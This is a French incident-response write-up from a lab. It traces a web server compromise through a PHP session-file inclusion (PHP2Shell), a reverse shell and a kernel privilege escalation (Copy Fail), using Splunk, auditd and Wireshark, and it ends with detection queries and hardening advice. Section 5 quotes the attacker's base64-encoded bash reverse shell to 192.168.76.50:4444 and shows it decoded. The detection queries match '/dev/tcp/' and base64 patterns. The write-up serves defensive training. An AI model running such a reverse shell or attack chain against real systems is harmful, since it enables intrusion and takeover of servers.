---
title: "Compromission de web01 via PHP2Shell et Copy Fail"
date: 2026-12-14
side: "blue"
tags: ["dfir", "splunk", "auditd", "php", "linux"]
summary: "Reconstruction d'une compromission de bout en bout sur le serveur web du lab, à partir d'une seule alerte. Un accès initial pré-authentifié via PHP2Shell, un reverse shell, puis une élévation root via Copy Fail, reconstitués en croisant journaux web, auditd et capture réseau dans Splunk."
draft: false
---

## Contexte

La machine web01 est un serveur Debian 13 sous Apache avec mod_php et PHP 8.4.24, qui héberge l'application vulnérable DVWA. Les journaux sont centralisés dans Splunk via des Universal Forwarders. Sur web01, auditd tourne avec plusieurs règles de surveillance, les clés www_exec, root_cmd, root_noauid et af_alg. Une capture réseau tcpdump est active pendant l'incident. L'attaquant opère depuis une machine Kali en 192.168.76.50.

L'objectif est de reconstruire la compromission de bout en bout sans connaître la réponse à l'avance, en partant d'une seule alerte.

Si vous voulez reproduire ce scénario, sachez que j'ai dû faire quelques modifications pour rendre l'exploit fonctionnel. Comme cela demande de bien comprendre la CVE et le script utilisé, je ne donne pas ces modifications : l'exercice reste bien plus intéressant à chercher soi-même, et il fait mieux apprécier la faille.

PoC PHP2Shell : https://github.com/ikow/php2shell-poc (chemin A)

PoC Copy Fail : https://github.com/theori-io/copy-fail-CVE-2026-31431

---

## 1. Le déclencheur

Tout commence par une alerte. Sur l'hôte web01, le compte www-data a exécuté une commande bash. Un compte de service web n'a aucune raison de lancer un shell interactif. C'est anormal, et cela justifie une investigation.

On cherche l'alerte.

```
index=linux sourcetype=linux_audit host=web01 "*bash*"
| table _time comm exe
```

![bash lancé par www-data](/images/php2shell_copyfail/bash_used.png)

On retient l'événement le plus ancien, à 11:27:04, avec son pid (8545) et son ppid (8542). C'est notre point d'ancrage.

![première commande bash de www-data](/images/php2shell_copyfail/first_bash.png)

---

## 2. Remonter l'arbre des processus

Pour comprendre d'où vient ce shell, on remonte au processus parent via le ppid.

```
index=linux sourcetype=linux_audit host=web01 pid=8542
```

![événement du parent de la première commande bash](/images/php2shell_copyfail/parent_first_bash.png)

Deux observations importantes.

D'abord, le champ auid vaut unset, soit 4294967295. Le processus ne descend donc pas d'une connexion interactive. Pas de SSH, pas de login. Il descend d'un daemon. Autrement dit, la commande vient du serveur web lui-même, pas d'un utilisateur connecté. On tient déjà une direction : l'attaque passe par le web.

Ensuite, en remontant encore d'un cran, le ppid pointe vers un processus qui ne renvoie aucun événement. C'est le processus Apache. Il tourne depuis le démarrage du service, donc il n'a pas d'execve récent, et la règle www_exec ne journalise que les execve. La chaîne de processus s'arrête ici, au serveur web.

Le fil ne casse pas, il change de source. On bascule des journaux système vers les journaux web.

---

## 3. Pivot vers les journaux web

On utilise l'horodatage comme pont. À 11:27:04, qu'a fait Apache ? La réponse est dans access.log. On règle le sélecteur de temps sur une fenêtre serrée autour de cet instant.

```
index=linux sourcetype=access_combined host=web01
| table _time clientip method uri_path uri_query status
| sort -_time
```

![activité web suspecte](/images/php2shell_copyfail/suspect_activity.png)

Les activités s'arrêtent à 11:27:04, le moment exact où la première commande bash a été lancée par www-data. On repère aussi un paramètre `page` qui pointe vers `/var/lib/php/sessions/`.

![une IP, une attaque](/images/php2shell_copyfail/ip.png)

Les requêtes proviennent de 192.168.76.50. On tient l'adresse de l'attaquant.

---

## 4. Vue d'ensemble de l'attaquant

Maintenant qu'on a l'adresse, on élargit la plage de temps pour voir tout ce que cette IP a fait.

```
index=linux sourcetype=access_combined host=web01 clientip=192.168.76.50
| table _time method uri_path uri_query status useragent
| sort -_time
```

![énumération et outils](/images/php2shell_copyfail/tools.png)

![visite de phpinfo.php](/images/php2shell_copyfail/phpinfo.png)

Cette vue raconte toute la phase web de l'attaque.

Les user-agents dévoilent les outils : whatweb, curl, nmap, et une dernière requête de reconnaissance sur phpinfo.php. L'attaquant cartographie la cible avant de frapper.

Viennent ensuite les tentatives d'exploitation. On voit un motif qui se répète : un POST vers /dvwa/index.php en code 200, suivi d'un GET vers /dvwa/vulnerabilities/fi/ avec un paramètre `page` qui pointe vers `/var/lib/php/sessions/`. Plusieurs de ces GET renvoient un code 500.

Un paramètre `page` qui vise le dossier des sessions PHP est anormal. C'est un indicateur de compromission fort.

Petite note intéressante : les requêtes d'exploitation n'ont pas de user-agent. Un vrai navigateur en envoie toujours un, un outil automatisé souvent pas.

---

## 5. Confirmer l'exécution avec ausearch

Les journaux Splunk montrent le comm et l'exe, mais pas les arguments complets : ils se trouvent dans un autre enregistrement auditd, de type EXECVE. Pour voir les commandes entières, on utilise ausearch directement sur web01, avec l'option -i qui décode tout en clair.

```
sudo ausearch -k www_exec -i
```

![commandes décodées (1)](/images/php2shell_copyfail/bash_command.png)

![commandes décodées (2)](/images/php2shell_copyfail/bash_command_2.png)

![commande bash de l'attaquant](/images/php2shell_copyfail/bash_command_3.png)

On voit les commandes complètes exécutées. La première confirme le reverse shell :

```
echo YmFzaCAtaSA+JiAvZGV2L3RjcC8xOTIuMTY4Ljc2LjUwLzQ0NDQgMD4mMQ== | base64 -d | bash
```

Version décodée :

```
bash -i >& /dev/tcp/192.168.76.50/4444 0>&1
```

L'inclusion exécute ce reverse shell. Or un reverse shell ne rend jamais la main : le script PHP ne se termine pas, Apache n'envoie jamais de réponse, et access.log n'écrit sa ligne qu'à la fin de la requête. La requête qui a déclenché le shell reste donc suspendue et n'apparaît pas dans les journaux web. C'est la raison de l'absence d'événement access.log après 11:27:04.

On voit ensuite la séquence complète post-compromission : la stabilisation du shell avec un pty Python, la commande `id` qui confirme uid=33 www-data, puis les commandes de l'attaquant.

Une erreur de ma part lors de la simulation : avoir utilisé Copy Fail avant d'avoir énuméré le noyau avec `uname -r`, ce qui n'est pas crédible. C'est pour cela que `uname -r` apparaît en dernier dans la timeline. Faisons comme si on n'avait rien vu.

---

## 6. Le reverse shell côté réseau

La connexion du reverse shell n'est pas dans access.log. Elle vit dans la capture. On ouvre le fichier pcap dans Wireshark et on filtre.

```
ip.addr == 192.168.76.50 && tcp.port == 4444
```

![paquets du reverse shell](/images/php2shell_copyfail/number_4444.png)

Clic droit, Follow TCP Stream, et on lit les commandes du shell en clair. Un serveur web qui initie une connexion sortante est anormal par nature.

![flux TCP (1)](/images/php2shell_copyfail/wireshark1.png)
![flux TCP (2)](/images/php2shell_copyfail/wireshark2.png)
![flux TCP (3)](/images/php2shell_copyfail/wireshark3.png)
![flux TCP (4)](/images/php2shell_copyfail/wireshark4.png)
![flux TCP du reverse shell](/images/php2shell_copyfail/wireshark5.png)

La preuve rejoint les commandes trouvées avec ausearch, à une information importante près, à la toute fin : une commande `id` avec uid=0, précédée de l'exécution d'un script. C'est la preuve d'une élévation root réussie.

---

## 7. Identification de l'accès initial : PHP2Shell

À ce stade, les preuves pointent vers une faille connue. L'injection d'un fichier de session dans `/var/lib/php/sessions/` via session.upload_progress, suivie d'une inclusion locale de ce fichier, correspond à PHP2Shell, soit les CVE-2026-109618 et CVE-2026-109619.

Le mécanisme tient en deux temps. D'abord un POST multipart (plusieurs types de données envoyés dans une même requête) dont le nom de fichier contient du code PHP, que PHP écrit tel quel dans le fichier de session sur le disque. Ensuite une inclusion locale de ce fichier de session via la page File Inclusion de DVWA, qui exécute le code. La LFI ne dépend pas de allow_url_include, elle fonctionne donc même avec les protections modernes contre l'inclusion distante.

![fichier de session corrompu dans /var/lib/php/sessions](/images/php2shell_copyfail/session_file.png)

Comme il s'agit d'une attaque que j'ai moi-même conçue, chercher à l'attribuer à un acteur n'aurait pas de sens. En revanche, identifier la CVE à partir des seules informations collectées reste un exercice intéressant.

---

## 8. L'élévation de privilèges : Copy Fail

En continuant la lecture ausearch sur la clé www_exec, le fil s'arrête après un `sh -c -- su`. Là encore, il ne casse pas, il change de contexte.

L'explication : après ce `su`, l'attaquant est root. Or la clé www_exec ne filtre que euid=33, www-data. Les commandes root ne portent plus cette clé. On pivote donc vers les autres clés. L'analyse du pcap dans Wireshark a montré que l'exécution d'un script a donné les privilèges root. Mais comment ?

Pour identifier la nature de l'élévation sans présupposer la réponse, on recherche le moment de l'exécution du script.

```
index=linux sourcetype=linux_audit host=web01 "www_exec"
| table _time comm exe proctitle
| sort _time
```

![exécution du script (Splunk)](/images/php2shell_copyfail/copyfail_splunk.png)

![événement python](/images/php2shell_copyfail/python_event.png)

En suivant le pid du processus qui a lancé le script Python, on voit en détail ce qu'il fait.

```
index=linux sourcetype=linux_audit host=web01 pid=8585
```

![appels AF_ALG (Splunk)](/images/php2shell_copyfail/copyfail_proof_splunk.png)

On repère de nombreux appels système socket de famille AF_ALG. Pour en vérifier la proportion :

![proportion des sockets](/images/php2shell_copyfail/socket.png)

Le script se sert donc de ces sockets pour son élévation de privilèges. C'est l'interface crypto du noyau, qu'un serveur web n'a aucune raison d'ouvrir.

Avec ces mots-clés, AF_ALG et élévation via `su`, on identifie CVE-2026-31431, Copy Fail. La faille se situe dans le sous-système cryptographique du noyau, via l'interface AF_ALG, et permet à un utilisateur local non privilégié d'obtenir root.

Note importante : si l'événement AF_ALG est visible, c'est qu'une règle auditd le capturait à l'avance. Face à une menace inconnue, le point de départ serait plutôt le `su` impossible et le script d'exploit, puis une analyse mémoire plus poussée. La règle af_alg :

```
-a always,exit -F arch=b64 -S socket -F a0=38 -k af_alg
```

---

## 9. Chronologie unifiée

On croise les sources pour reconstituer la timeline complète.

```
index=linux sourcetype=linux_audit host=web01 ("af_alg" OR "root_noauid" OR "www_exec")
| table _time key comm exe
| sort _time
```

![timeline unifiée (1)](/images/php2shell_copyfail/recap1.png)
![timeline unifiée (2)](/images/php2shell_copyfail/recap2.png)
![timeline unifiée (3)](/images/php2shell_copyfail/recap3.png)

---

## 10. Ce que chaque source a vu, et n'a pas vu

Le point le plus formateur de cette investigation est la complémentarité des sources.

Les journaux web ont montré l'injection et les tentatives ratées, mais pas le reverse shell, ni la requête du succès restée suspendue.

auditd a montré l'exécution côté système, avec un angle mort : les commandes root descendues d'Apache n'ont pas d'auid, donc la règle root_cmd, qui filtre auid supérieur ou égal à 1000, les rate. Seule la règle root_noauid les rattrape.

La capture réseau a montré le reverse shell, invisible partout ailleurs.

Aucune source seule ne suffit. La détection en couches est ce qui permet de reconstruire toute la chaîne.

---

## 11. Règles de détection recommandées

À partir de cette investigation, voici les détections à déployer.

Inclusion locale vers le dossier des sessions.

```
index=linux sourcetype=access_combined host=web01 uri_path="*/vulnerabilities/fi/*"
| search uri_query="*sessions*" OR uri_query="*/var/*" OR uri_query="*..*"
```

Exécution suspecte par le serveur web.

```
index=linux sourcetype=linux_audit host=web01 "www_exec" ("base64" OR "/dev/tcp/" OR "sh" OR "bash")
```

Signature Copy Fail, ouverture d'un socket AF_ALG.

```
index=linux sourcetype=linux_audit host=web01 "af_alg"
```

Commandes root sans auid.

```
index=linux sourcetype=linux_audit host=web01 "root_noauid"
```

Rafale de requêtes identiques liée à la course d'exploitation.

```
index=linux sourcetype=access_combined host=web01 clientip=192.168.76.50
| bin _time span=10s
| stats count by _time, clientip
| where count > 5
```

Le dépôt du PoC fournit aussi des règles Sigma et Suricata, à comparer avec ces détections.

---

## 12. Recommandations de durcissement

Appliquer le correctif PHP, version 8.4.27 ou supérieure pour la branche 8.4.

Appliquer le correctif noyau contre Copy Fail.

Désactiver session.upload_progress si la fonctionnalité n'est pas utilisée.

Faire tourner le forwarder avec un compte au moindre privilège, et surveiller le canal des sessions PHP.

Masquer la version de PHP, expose_php à Off, pour ralentir la reconnaissance.

---

## Conclusion

Partant d'une seule alerte, un shell lancé par www-data, l'investigation a reconstruit une chaîne complète : un accès initial pré-authentifié via PHP2Shell, une exécution de code, un reverse shell, puis une élévation root via Copy Fail. L'exercice montre surtout qu'aucune source de journaux ne suffit seule, et que la valeur de l'analyste est de pivoter entre elles pour reconstituer l'histoire.

---

## Bonus : point de vue attaquant

![énumération nmap](/images/php2shell_copyfail/nmap.png)
![énumération whatweb](/images/php2shell_copyfail/whatweb.png)
![énumération curl](/images/php2shell_copyfail/curl.png)
![version de PHP](/images/php2shell_copyfail/php_version.png)
![page File Inclusion](/images/php2shell_copyfail/file_inclusion_page.png)
![RCE confirmée](/images/php2shell_copyfail/id_confirmed_php2shell.png)
![web shell échoué](/images/php2shell_copyfail/web_shell_failed.png)
![tentative de web shell](/images/php2shell_copyfail/web_shell_attempt.png)
![web shell réussi](/images/php2shell_copyfail/web_shell_success.png)
![version du noyau](/images/php2shell_copyfail/kernel_version.png)
![transfert du PoC Copy Fail](/images/php2shell_copyfail/copyfail_download.png)
![Copy Fail réussi](/images/php2shell_copyfail/root.png)